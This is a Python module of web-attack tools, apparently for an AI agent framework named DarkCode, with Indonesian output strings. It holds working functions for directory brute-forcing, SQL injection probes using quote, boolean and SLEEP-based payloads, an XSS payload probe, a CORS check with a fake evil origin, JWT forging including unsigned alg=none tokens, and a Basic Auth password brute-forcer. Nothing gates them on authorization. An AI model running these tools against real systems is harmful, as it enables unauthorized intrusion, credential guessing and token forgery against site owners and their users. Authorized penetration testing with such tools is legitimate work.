from __future__ import annotations

import asyncio
import base64
import hashlib
import hmac
import json
import re
import time

import httpx

from darkcode.tools.base import get_ctx, tool
from darkcode.tools.wordlists import DIRS, PASSWORDS

UA = "Mozilla/5.0 (compatible; DarkCode/0.1)"
SQL_ERRORS = (
    "you have an error in your sql syntax", "unclosed quotation mark",
    "sqlstate", "pg_query", "ora-0", "mysql_fetch", "sqlite3.",
    "quoted string not properly terminated", "syntax error at or near",
)


@tool("dir_bruteforce", "Brute-force path/direktori dari wordlist.",
      {"type": "object", "properties": {
          "base": {"type": "string"}, "concurrency": {"type": "integer"},
          "words": {"type": "array", "items": {"type": "string"}}},
       "required": ["base"]}, danger="network", category="web")
async def dir_bruteforce(base: str, concurrency: int = 30,
                         words: list[str] | None = None) -> str:
    ctx = get_ctx()
    verify_tls = getattr(getattr(ctx, "cfg", None), "verify_tls", True) if ctx else True
    base = base.rstrip("/")
    words = words or list(DIRS)
    sem = asyncio.Semaphore(concurrency)
    hits = []

    async with httpx.AsyncClient(follow_redirects=False, verify=verify_tls,
                                 timeout=10, headers={"User-Agent": UA}) as c:
        async def probe(word: str):
            async with sem:
                try:
                    r = await c.get(f"{base}/{word}")
                    if r.status_code not in (404, 400) and r.status_code < 500:
                        hits.append(f"{r.status_code:>3}  {len(r.content):>7}b  /{word}")
                except Exception:
                    pass

        await asyncio.gather(*(probe(w) for w in words))
    return "\n".join(sorted(hits)) or "(tidak ada temuan)"


@tool("sqli_probe", "Probe SQL injection (error, boolean, time-based).",
      {"type": "object", "properties": {"url": {"type": "string"},
                                        "param": {"type": "string"}},
       "required": ["url", "param"]}, danger="network", category="web")
async def sqli_probe(url: str, param: str) -> str:
    ctx = get_ctx()
    payloads = ["'", "''", "\\", "'-- -", "\"", "')", "' OR '1'='1", "' AND 1=1-- -"]
    findings = []
    async with httpx.AsyncClient(verify=ctx.cfg.verify_tls, timeout=25,
                                 follow_redirects=True, headers={"User-Agent": UA}) as c:
        base = await c.get(url)
        baseline_len = len(base.text)
        for payload in payloads:
            sep = "&" if "?" in url else "?"
            r = await c.get(f"{url}{sep}{param}={httpx.QueryParams({'x': payload})['x']}")
            body = r.text.lower()
            if any(e in body for e in SQL_ERRORS):
                findings.append(f"[error-based] payload={payload!r} status={r.status_code}")
            if payload == "' AND 1=1-- -" and abs(len(r.text) - baseline_len) < 30:
                findings.append("[boolean hint] respons stabil untuk kondisi TRUE")
        # time-based
        start = time.perf_counter()
        await c.get(f"{url}{'&' if '?' in url else '?'}{param}='%20AND%20SLEEP(3)--%20-")
        elapsed = time.perf_counter() - start
        if elapsed > 2.5:
            findings.append(f"[time-based] delay {elapsed:.1f}s terdeteksi")
    return "\n".join(dict.fromkeys(findings)) or "(tidak ada indikasi)"


@tool("xss_probe", "Deteksi refleksi payload XSS pada parameter.",
      {"type": "object", "properties": {"url": {"type": "string"},
                                        "param": {"type": "string"}},
       "required": ["url", "param"]}, danger="network", category="web")
async def xss_probe(url: str, param: str) -> str:
    ctx = get_ctx()
    marker = "dc7x3z"
    payload = f"{marker}\"><svg/onload=alert(1)>"
    async with httpx.AsyncClient(verify=ctx.cfg.verify_tls, timeout=20,
                                follow_redirects=True, headers={"User-Agent": UA}) as c:
        r = await c.get(f"{url}{'&' if '?' in url else '?'}{param}={payload}")
    hits = []
    if payload in r.text:
        hits.append("refleksi utuh (tanpa encoding) — kemungkinan XSS")
    elif marker in r.text:
        hits.append("marker ter-refleksi tapi ter-encoding — cek konteks manual")
    snippet = re.search(rf".{{0,80}}{marker}.{{0,120}}", r.text, re.DOTALL)
    if snippet:
        hits.append(f"konteks: ...{snippet.group(0)}...")
    return "\n".join(hits) or "(tidak ter-refleksi)"


@tool("cors_check", "Cek miskonfigurasi CORS.",
      {"type": "object", "properties": {"url": {"type": "string"}},
       "required": ["url"]}, danger="network", category="web")
async def cors_check(url: str) -> str:
    evil = "https://evil.example"
    async with httpx.AsyncClient(timeout=20, follow_redirects=True) as c:
        r = await c.get(url, headers={"Origin": evil})
    acao = r.headers.get("access-control-allow-origin", "-")
    acac = r.headers.get("access-control-allow-credentials", "-")
    verdict = "aman"
    if acao == "*" and acac == "true":
        verdict = "RISIKO: wildcard + credentials"
    elif evil in acao:
        verdict = "RISIKO: origin sembarang dipantulkan"
    return f"ACAO: {acao}\nACAC: {acac}\nVerdict: {verdict}"


@tool("http_methods", "Enumerasi method HTTP yang diizinkan.",
      {"type": "object", "properties": {"url": {"type": "string"}},
       "required": ["url"]}, danger="network", category="web")
async def http_methods(url: str) -> str:
    out = []
    async with httpx.AsyncClient(timeout=15, follow_redirects=False) as c:
        for method in ("GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "TRACE"):
            try:
                r = await c.request(method, url)
                allow = r.headers.get("allow", "")
                out.append(f"{method:<7} {r.status_code} {allow}")
            except Exception as exc:
                out.append(f"{method:<7} ERROR {exc}")
    return "\n".join(out)


@tool("jwt_decode", "Decode JWT tanpa verifikasi.",
      {"type": "object", "properties": {"token": {"type": "string"}},
       "required": ["token"]}, danger="safe", category="web")
async def jwt_decode(token: str) -> str:
    parts = token.split(".")
    if len(parts) < 2:
        return "ERROR: bukan JWT"

    def dec(seg: str) -> str:
        return base64.urlsafe_b64decode(seg + "=" * (-len(seg) % 4)).decode(errors="replace")

    return f"HEADER:\n{json.dumps(json.loads(dec(parts[0])), indent=2)}\n\nPAYLOAD:\n{dec(parts[1])}"


@tool("jwt_forge", "Forge JWT HS256 (alg=none juga bisa).",
      {"type": "object", "properties": {
          "payload": {"type": "string", "description": "JSON payload"},
          "secret": {"type": "string"}, "alg": {"type": "string"}},
       "required": ["payload"]}, danger="safe", category="web")
async def jwt_forge(payload: str, secret: str = "", alg: str = "HS256") -> str:
    def b64(data: bytes) -> str:
        return base64.urlsafe_b64encode(data).decode().rstrip("=")

    header = b64(json.dumps({"alg": alg, "typ": "JWT"}).encode())
    body = b64(payload.encode())
    signing_input = f"{header}.{body}".encode()
    if alg.lower() == "none":
        return f"{header}.{body}."
    sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return f"{header}.{body}.{b64(sig)}"


@tool("basic_auth_brute", "Brute-force HTTP Basic Auth dari wordlist.",
      {"type": "object", "properties": {
          "url": {"type": "string"}, "username": {"type": "string"},
          "passwords": {"type": "array", "items": {"type": "string"}}},
       "required": ["url", "username"]}, danger="network", category="web")
async def basic_auth_brute(url: str, username: str,
                           passwords: list[str] | None = None) -> str:
    for password in passwords or list(PASSWORDS):
        async with httpx.AsyncClient(timeout=15) as c:
            r = await c.get(url, auth=(username, password))
        if r.status_code != 401:
            return f"DITEMUKAN: {username}:{password} -> HTTP {r.status_code}"
    return "(tidak ada yang cocok)"